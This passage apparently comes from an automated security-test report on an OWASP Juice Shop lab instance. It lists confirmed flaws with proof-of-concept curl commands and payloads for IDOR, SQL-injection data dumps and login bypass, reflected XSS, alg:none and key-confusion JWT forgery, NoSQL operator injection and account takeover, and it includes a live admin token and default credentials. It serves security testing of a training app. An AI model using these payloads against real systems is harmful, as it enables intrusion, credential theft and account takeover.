Several endpoints intended for administrators are reachable with a plain customer JWT. GET /api/Users returns all 25 user records (emails, roles incl. admin accounts) and GET /api/Users/1 returns the admin record; GET /api/Complaints exposes other users' complaint messages; GET /rest/admin/application-configuration returns the full application config; GET /api/Feedbacks, /api/Quantitys, /api/Challenges, /api/Deliverys also return 200 for a customer. This enables user enumeration and disclosure of sensitive configuration/data.

**PoC:**

```
curl -s http://juice:3000/api/Users -H "Authorization: Bearer $CUSTOMER_TOKEN"
-> {"status":"success","data":[{"id":1,"username":"","email":"admin@juice-sh.op","role":"admin",...},{"id":2,...,"email":"jim@juice-sh.op","role":"customer"},...]} (count=25)
curl -s http://juice:3000/api/Users/1 -H auth -> {"status":"success","data":{"id":1,"email":"admin@juice-sh.op","role":"admin",...}}
curl -s http://juice:3000/api/Complaints -H auth -> {"status":"success","data":[{"UserId":3,"message":"..."}]}
curl -s http://juice:3000/rest/admin/application-configuration -H auth -> {"config":{"server":{...},"application":{...}}} (HTTP 200)
```

### #401 — IDOR: any authenticated user can read any other user's basket via /rest/basket/:id

- **Severity:** high
- **State:** confirmed
- **From intent:** Test broken access control on http://juice:3000 by attempting IDOR/enumeration against /rest/basket/:id, /api/Users, /rest/user/:id, order history, and admin-only endpoints to access or manipulate other users' data without authorization.

The basket REST endpoint /rest/basket/:id does not verify that the requested basket belongs to the authenticated user. A low-privilege customer (id=25, basket bid=6) supplied an arbitrary basket id and received the basket of user id=1 (admin@juice-sh.op), including its products and BasketItem records (quantities, timestamps).

**PoC:**

```
1) Register/login as normal customer -> JWT with bid=6, id=25.
2) curl -s http://juice:3000/rest/basket/1 -H "Authorization: Bearer $CUSTOMER_TOKEN"
Response (HTTP 200):
{"status":"success","data":{"id":1,"coupon":null,"UserId":1,"Products":[{"id":1,"name":"Apple Juice (1000ml)",...,"BasketItem":{"ProductId":1,"BasketId":1,"id":1,"quantity":2}}, ...]}}
Our own basket is /rest/basket/6 (UserId:25); basket 1 belongs to admin (UserId:1).
```

### #399 — Missing authorization on product catalog: customer can create and modify products (POST/PUT /api/Products)

- **Severity:** high
- **State:** confirmed
- **From intent:** Test broken access control on http://juice:3000 by attempting IDOR/enumeration against /rest/basket/:id, /api/Users, /rest/user/:id, order history, and admin-only endpoints to access or manipulate other users' data without authorization.

Product catalog write operations do not enforce admin authorization. A normal customer created a new product and modified an existing product's description. This allows tampering with the shop catalog (and potentially stored-XSS via description fields). The tampered description was reverted afterward using the admin token.

**PoC:**

```
# Create product as customer
curl -s -X POST http://juice:3000/api/Products -H "Authorization: Bearer $CUSTOMER_TOKEN" -H 'Content-Type: application/json' -d '{"name":"HACKED-PROD-391","description":"unauthz product","price":0.01,"image":"x.jpg"}'
-> HTTP 201 {"status":"success","data":{"id":58,"name":"HACKED-PROD-391",...}}
# Modify product 1
curl -s -X PUT http://juice:3000/api/Products/1 -H "Authorization: Bearer $CUSTOMER_TOKEN" -H 'Content-Type: application/json' -d '{"description":"tampered"}'
-> HTTP 200 (GET /api/Products/1 then shows "description":"tampered")
```

### #395 — SQL Injection in product search endpoint /rest/products/search (q parameter)

- **Severity:** critical
- **State:** confirmed
- **From intent:** Test injection on http://juice:3000 by probing the product search (/rest/products/search?q=), /api/Products, and other REST/API query parameters for SQL injection and reflected/stored XSS (including DOM and mXSS payloads).

The `q` parameter of GET /rest/products/search is concatenated directly into a raw SQLite query (SELECT * FROM Products WHERE name LIKE '%<q>%' ...). The query is error-based and UNION-injectable (10 columns). An attacker can dump the entire Users table (emails + MD5 password hashes) and inject arbitrary content into responses.

Verified payloads:
- Boolean/all-rows bypass: q=apple')) OR 1=1--  -> returns the full product catalog instead of only apple products.
- Column enumeration: q=banana')) UNION SELECT 1,2,3,4,5,6,7,8,9-- -> HTTP 500 "SQLITE_ERROR: SELECTs to the left and right of UNION do not have the same number of result columns"; 10 columns -> HTTP 200.
- Data exfiltration: q=banana')) UNION SELECT id,email,password,1,1,1,1,1,1,1 FROM Users--  -> returned 20 user records including admin@juice-sh.op with MD5 hash 0192023a7bbd73250516f069df18b500.
- Content injection: q=banana')) UNION SELECT 1,'<script>alert(1)</script>','xssdesc',1,1,1,1,1,1,1--  -> script tag reflected unescaped in JSON response.

Impact: full database compromise (credential theft, authentication bypass potential), plus arbitrary reflected content. Server returned verbose SQLITE_ERROR messages aiding exploitation.

**PoC:**

```
curl -s "http://juice:3000/rest/products/search?q=banana%27%29%29%20UNION%20SELECT%20id,email,password,1,1,1,1,1,1,1%20FROM%20Users--"
# => {"status":"success","data":[{"id":1,"name":"admin@juice-sh.op","description":"0192023a7bbd73250516f069df18b500",...},...]}  (20 users dumped)

curl -s "http://juice:3000/rest/products/search?q=apple%27%29%29%20OR%201%3D1--"
# => returns entire product catalog (SQLi all-rows bypass)
```

### #394 — SQL-injection authentication bypass in POST /rest/user/login

- **Severity:** critical
- **State:** confirmed
- **From intent:** Test authentication and JWT handling at http://juice:3000 by probing /rest/user/login for SQL-injection auth bypass and weak/default admin credentials, then assess session JWT for forgery (alg:none, RS256/HS256 confusion, weak secret) and injectable token claims.

The login endpoint builds its SQL query by string concatenation of the email/password fields. Supplying email `admin@juice-sh.op'--` (or `' OR 1=1--`) with any password bypasses authentication and returns a valid JWT for the admin account (id 1, role=admin). The resulting token was used successfully against the admin-only GET /api/Users endpoint (HTTP 200, full user list), confirming privileged impersonation.

**PoC:**

```
POST /rest/user/login HTTP/1.1
Host: juice:3000
Content-Type: application/json

{"email":"admin@juice-sh.op'--","password":"x"}

Response 200 returns a valid admin JWT:
{"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3AiLCJwYXNzd29yZCI6IjAxOTIwMjNhN2JiZDczMjUwNTE2ZjA2OWRmMThiNTAwIiwicm9sZSI6ImFkbWluIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IiIsInByb2ZpbGVJbWFnZSI6ImFzc2V0cy9wdWJsaWMvaW1hZ2VzL3VwbG9hZHMvZGVmYXVsdEFkbWluLnBuZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMC0yNiAxNjoxMzoyOS4yNTYgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMC0yNiAxNjoxMzoyOS4yNTYgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjoxLCJpYXQiOjE3OTMwMzEyNzF9.SXU4AESkNRSd9WlnXA3A3K5Al2wBIUPGLrhj4hXrt1pw8uyFw4LQmTPhE5j7ntS52VvG0MOJ1HnVlXMrCnx76f1HNA2gxU-4DAcUyut5mxsa0B9qLVsjLHQWcPRx22uLAG33PiDL-Y34Dxo43rN_UtLzyud-Tk-cf2fDwTgT73I","bid":1,"umail":"admin@juice-sh.op"}}

Also {"email":"' OR 1=1--","password":"x"} returns the same admin token. The email is concatenated into a raw SQL query, so `'--` terminates the query and comments out the password check, authenticating as admin (id 1, role admin).
```

### #393 — Default/weak admin credentials admin@juice-sh.op:admin123

- **Severity:** high
- **State:** confirmed
- **From intent:** Test authentication and JWT handling at http://juice:3000 by probing /rest/user/login for SQL-injection auth bypass and weak/default admin credentials, then assess session JWT for forgery (alg:none, RS256/HS256 confusion, weak secret) and injectable token claims.

The default administrator account uses the well-known Juice Shop default password "admin123". Logging in with admin@juice-sh.op / admin123 returns an admin JWT (the embedded MD5 password hash 0192023a7bbd73250516f069df18b500 corresponds to md5("admin123")). This grants full administrative access without any exploitation.

**PoC:**

```
POST /rest/user/login HTTP/1.1
Host: juice:3000
Content-Type: application/json

{"email":"admin@juice-sh.op","password":"admin123"}

Response 200: returns a valid JWT with role "admin", id 1, umail admin@juice-sh.op.
```


## Facts

- **#499** (inferred) CSRF testing of http://juice:3000 state-changing endpoints was not executed before the step budget expired, so no anti-CSRF token presence/absence or cross-origin acceptance could be observed.
- **#497** (inferred) Intent 409 (SSRF/open-redirect testing of juice:3000 /redirect?to=, profile-image URL fields) was NOT executed — no requests were sent before the step budget expired, so no new evidence was obtained.
- **#492** (observed) GET http://juice:3000/rest/memories is unauthenticated and returns every user's uploaded Photo Wall images together with captions and owner email addresses, but the intent's EXIF/GPS/steganography analysis of those ten images (favorite-hiking-place.png, IMG_4253.jpg, BeeHaven.png, magnet-<ts>.jpg, etc.) was not completed because the run budget expired before the files could be downloaded and inspected — the steg/geo vehicle flagged in fact 476 still needs decoding (geoStalkingMetaChallenge 103 hiking-place GPS, geoStalkingVisualChallenge 104 IMG_4253 EXIF, hiddenImageChallenge character).
- **#487** (observed) The LLM/AI surface on http://juice:3000 is the single endpoint POST /rest/chat (SSE, unauthenticated, CORS *, no rate limit, no server-side prompt guard — it accepts a fully client-supplied messages array including role:"system"), but the back-end Ollama provider at 127.0.0.1:11434 (model gemma4:e4b) is not deployed and every request fails with ECONNREFUSED, so prompt injection, system-prompt extraction, coupon/tool abuse and chatbot-output XSS could not be triggered (all four chatbot challenges remain unsolved).
- **#486** (inferred) Auth-matrix enumeration of juice:3000 /api/* Sequelize collections was not completed in intent 475 before the budget expired, so no additional missing-auth-middleware collection endpoints are confirmed by this run beyond existing fact 468 (POST /api/SecurityAnswers unauthenticated).
- **#485** (observed) The GDPR data-export flow on http://juice:3000 is a single POST /rest/user/data-export endpoint (no GET :code download-code variant exists — those paths 500 "Unexpected path") whose export is scoped solely by the bearer token's unverified email claim: unsigned alg:none tokens yield any user's full personal data (admin's 4 orders + 3 reviews, john's and emma's photo-wall memories) while body userId/UserId/id/email fields are ignored.
- **#483** (observed) Authorization matrix sweep of http://juice:3000's /api/* Sequelize collections found two write routes with NO auth middleware at all — PUT /api/Products/:id and PUT /api/Hints/:id both execute anonymously and persist changes (unauthenticated product-price/description tampering and challenge-hint tampering confirmed and reverted) — while nearly every other secured write/read route exhibits a per-verb JWT-verifier inversion in which a forged alg:none token is accepted but a genuine login-issued RS256 token is rejected with "error:1E08010C:DECODER routines::unsupported".
- **#477** (observed) The GDPR "data erasure" for chris.pike@juice-sh.op is only a soft delete: the Users row (id 14, password hash 10a783b9ed19ea1c67c3a27699f0095b) survives with deletedAt set, a fresh login by the erased account is blocked only by Sequelize's paranoid filter but succeeds through the SQL-injection login (email "chris.pike@juice-sh.op'--" -> 200 RS256 token, bid 17, flipping ghostLoginChallenge to solved), and JWTs issued before deletion remain fully honoured afterwards including writes — proven generically on a controlled account whose soft delete left its pre-deletion token writing to the API.
- **#476** (observed) Steganographic/metadata analysis of all images served from http://juice:3000 recovered NO hidden payload and did NOT solve hiddenImageChallenge: 180 product images (jpg/jpeg/png/avif from /assets/public/images/products/), plus JuiceShop_Logo.png, chatbotAvatar.png, deluxe/blankBoxes.png, padding/1px.png, no-results.png and juicy_chatbot.jpg were downloaded and byte-analysed with custom Python parsers — every file ends exactly at its EOI/IEND/box boundary with zero trailer bytes, no embedded ZIP/JPEG/PNG/7z/RAR/PEM/flag{} signatures inside any segment, no PNG tEXt/iTXt/eXIf chunks, decoded IDAT data exactly matches expected raw size (no hidden second image), and the only EXIF/XMP found (3d_keychain.jpg, APP1 4246 B) contains just "OpenSCAD" and an imgur URL; the only text hiding in plain sight is the printable ASCII art in sticker.png ("OWASP Juice Shop" sticker) rendered via a pure-Python PNG plotter.
- **#468** (observed) Account takeover of admin@juice-sh.op proven end-to-end via the unauthenticated security-answer WRITE primitive: the answer row for UserId 1 was overwritten through PUT /api/SecurityAnswers/1 (auth bypassed with an unsigned alg:none token; POST on the same collection needs no token at all), then POST /rest/user/reset-password with the attacker-chosen answer returned the admin record and set a new password, and POST /rest/user/login yielded a valid RS256 admin JWT that reads admin-only /api/Users — no cracking or guessing of the original answer was required.
- **#466** (observed) NoSQL-operator injection confirmed on PATCH http://juice:3000/rest/products/reviews: body.id is passed unsanitised into a MarsDB/Mongo-style update so operators ($ne, $in, $gt, $regex) match and modify arbitrary reviews of other users without any ownership check — a low-privilege customer updated reviews authored by admin@juice-sh.op and basil@juice-sh.op ({"$in":[id1,id2]} -> modified:2) and {"id":{"$ne":-1}} rewrote all 30 reviews across 12 authors, flipping noSqlReviewsChallenge to solved.
- **#462** (observed) The coupon validation on http://juice:3000 is entirely client-side (Angular campaigns table in main.js with validOn day-timestamps and discounts 40-75%) but the client-side couponData is NOT merely advisory: the server recomputes the discount from a base64(campaignCode-validOnTimestamp) pair, so redeeming an expired high-value campaign coupon (WMNSDY2019, 75%) by hand-crafting the couponData for its 2019 validOn date succeeded and flipped the "Expired Coupon"/manipulateClockChallenge to solved=true, while the "Forged Coupon" (>=80%) challenge could NOT be forged because the server looks the discount up in its own campaign table instead of trusting a client-supplied value.
- **#459** (observed) http://juice:3000 discloses an outdated, CVE-laden dependency inventory (package.json.bak = juice-shop 6.2.0-SNAPSHOT, package-lock.json.bak with 1968 exact package versions) unauthenticated via the /ftp %2500.md filter bypass while the running build reports version 20.3.0, and the pinned JWT stack (jsonwebtoken 8.5.1 + express-jwt 0.1.3) is demonstrably exploitable on the live app: HS256/384/512 tokens signed with the publicly downloadable /encryptionkeys/jwt.pub RSA public key are accepted as admin, flipping the app's own "Forged Signed JWT" (jwtForgedChallenge) flag.
- **#457** (observed) Offline cracking of the leaked /api/SecurityAnswers answer hashes did NOT succeed: the 22 stored answers are a deterministic but non-standard (likely keyed/peppered) SHA256-family transform of the plaintext, not plain SHA256 as fact 437 assumed, so ~500 targeted Juice Shop seed-answer candidates and rockyou-style guesses all missed; however I confirmed end-to-end that /rest/user/reset-password compares the stored transform correctly and yields account takeover of a controlled user when the true plaintext answer is supplied, and that the reset flow cannot be bypassed by type juggling.
- **#451** (observed) The UNION SQL injection in /rest/products/search?q= exposes 10 soft-deleted (deletedAt IS NOT NULL) catalog rows that are hidden from all normal endpoints, and the deleted product id=10 "Christmas Super-Surprise-Box (2014 Edition)" can be added to the basket and checked out successfully, flipping christmasSpecialChallenge to solved — proving resurrection/purchase of deleted products (product-access / business-logic flaw).
- **#444** (observed) GET http://juice:3000/api/Challenges is an unauthenticated coverage oracle (identical bytes with and without an admin token) that returns all 116 built-in challenges with their live solved flags: at baseline 21 solved / 18 Docker-disabled / 78 unsolved-and-not-disabled, and two intended-trigger probes I ran (SQLi login as bender@juice-sh.op, alg:none JWT impersonating jwtn3d@juice-sh.op) flipped loginBenderChallenge and jwtUnsignedChallenge to solved, taking the app's own count to 23.
- **#443** (observed) The NextGen B2B API POST /b2b/v2/orders enforces only a valid-JWT check (no role/ownership authorization) and its order payload is a non-functional stub: orderLinesData/orderLines are never parsed (no XXE/SSRF/deserialization reachable), and the only bypass observed is the app-wide alg:none JWT forgery, while the deprecated B2B complaint upload blocks XML/YAML before parsing (410).
- **#438** (observed) The downloadable crypto artefacts on http://juice:3000/ftp implement unpadded, deterministic per-character textbook RSA with a hardcoded 1024-bit modulus and e=65537 (recovered verbatim by decompiling encrypt.pyc), so the "confidential" announcement_encrypted.md was fully decrypted without any key via a codebook attack on its 43-symbol alphabet (1194 ciphertext lines -> readable text ending "Give us all your money." / "URL: /#/tokensale-ico-ea"), and the eastere.gg base64 blob decodes via ROT13 to the hidden unauthenticated page /the/devs/are/so/funny/they/hid/an/easter/egg/within/the/easter/egg ("Welcome to Planet Orangeuze", HTTP 200).
- **#437** (observed) Admin-privileged read surface reachable on http://juice:3000 includes /api/SecurityAnswers (all users' hashed security answers, even with a customer-role token) and /api/Cards (masked PANs), plus /api/PrivacyRequests, /api/Quantitys, /api/Deliverys, /api/Challenges, /api/Complaints, /api/Feedbacks and /rest/admin/application-configuration, all HTTP 200 without genuine admin authorization.
- **#433** (observed) Using the mass-assignment admin account (evil391@test.local, id=26) on http://juice:3000, privileged writes are vulnerable: PUT /api/Users/:id enforces NO authorization (even a customer-role token can change any user's password and role, yielding account takeover + privilege escalation), PUT /rest/wallet/balance credits a client-supplied balance to the wallet with no payment validation, and GET /api/SecurityAnswers exposes every user's hashed password-recovery answer to non-admin tokens; the dedicated /rest/user/reset-password does correctly require the security answer.
- **#428** (observed) Business-logic testing of http://juice:3000 confirmed two monetary flaws (negative basket quantity => negative order total + wallet credit, and free Deluxe upgrade with an empty paymentMode) while the coupon path proved largely inert server-side (empty/nonexistent coupon codes return 404 "Invalid coupon." and the legacy coupons_2013.md.bak codes are all rejected) and PUT /rest/wallet/balance requires a genuine payment (402 "Payment not accepted.").
- **#427** (observed) File upload on http://juice:3000/file-upload is content/type-unrestricted (extension denylist only: .xml/.yaml/.yml -> 410 "deprecated", everything else incl. .exe/.html/.svg no-extension -> 204) but XXE could not be triggered and path-traversal file write, stored-XSS and overwrite of /ftp/legal.md all failed.
- **#417** (observed) The SQL injection in /rest/products/search?q= is a full UNION-based data-exfiltration primitive: the entire SQLite database (22 tables) was dumped, including all Users emails + MD5 password hashes, SecurityAnswers, credit-card numbers, home addresses, wallet balances, deluxe/TOTP secrets, and a leaked crypto wallet seed phrase.
- **#415** (observed) http://juice:3000 exposes broad unauthenticated information disclosure through /ftp, /metrics, /api-docs, /.well-known/security.txt and verbose Express error pages, and /rest/user/security-question lets anyone enumerate accounts and read their password-recovery question.
- **#408** (observed) JWT claims are trusted without signature verification: a fully fabricated alg:none token impersonating user id=2 with role=admin and a non-existent email was accepted on /api/Users (200) and /rest/basket/2 (200).
- **#407** (observed) Authentication on http://juice:3000 is broken in multiple ways: login is SQL-injectable, default admin:admin123 works, and unsigned alg:none JWTs are accepted (full forged-token authentication bypass).
- **#400** (observed) Broken access control pervasive on http://juice:3000: a low-privilege customer can read any user's basket (IDOR /rest/basket/:id), enumerate all users via admin-only /api/Users, read /api/Complaints, create/modify products without admin rights, modify other users' basket items via PUT /api/BasketItems/:id, and self-register as admin via mass assignment.

## Assets

### service (1)
- `|`

### endpoint (26)
- `http://juice:3000/file-upload|post` · parent: http://juice:3000|
- `http://juice:3000/encryptionkeys/jwt.pub|get` · parent: http://juice:3000|
- `http://juice:3000/metrics|get` · parent: http://juice:3000|
- `http://juice:3000/api/securityquestions|get` · parent: http://juice:3000|
- `http://juice:3000/rest/products/search?q=|get` · parent: http://juice:3000|
- `http://juice:3000/api/users|get` · parent: http://juice:3000|
- `http://juice:3000/api/products|post` · parent: http://juice:3000|
- `http://juice:3000/rest/admin/application-version|get` · parent: http://juice:3000|
- `http://juice:3000/api/securityanswers|get` · parent: http://juice:3000|
- `http://juice:3000/rest/chat|post` · parent: http://juice:3000|
- `http://juice:3000/rest/basket/:id|get` · parent: http://juice:3000|
- `http://juice:3000/api/basketitems/:id|put` · parent: http://juice:3000|
- `http://juice:3000/rest/user/login|post` · parent: http://juice:3000|
- `http://juice:3000/ftp|get` · parent: http://juice:3000|
- `http://juice:3000/rest/user/security-question|get` · parent: http://juice:3000|
- `http://juice:3000/api-docs|get` · parent: http://juice:3000|
- `http://juice:3000/rest/deluxe-membership|post` · parent: http://juice:3000|
- `http://juice:3000/rest/basket/:id/coupon/:code|put` · parent: http://juice:3000|
- `http://juice:3000/the/devs/are/so/funny/they/hid/an/easter/egg/within/the/easter/egg|get` · parent: http://juice:3000|
- `http://juice:3000/ftp/encrypt.pyc|get` · parent: http://juice:3000|
- `http://juice:3000/api/challenges|get` · parent: http://juice:3000|
- `http://juice:3000/ftp/package-lock.json.bak%2500.md|get` · parent: http://juice:3000|
- `http://juice:3000/rest/products/reviews|patch` · parent: http://juice:3000|
- `http://juice:3000/api/securityanswers|put` · parent: http://juice:3000|
- `http://juice:3000/assets/public/images/uploads/|` · parent: http://juice:3000|
- `http://juice:3000/rest/user/data-export|post` · parent: http://juice:3000|

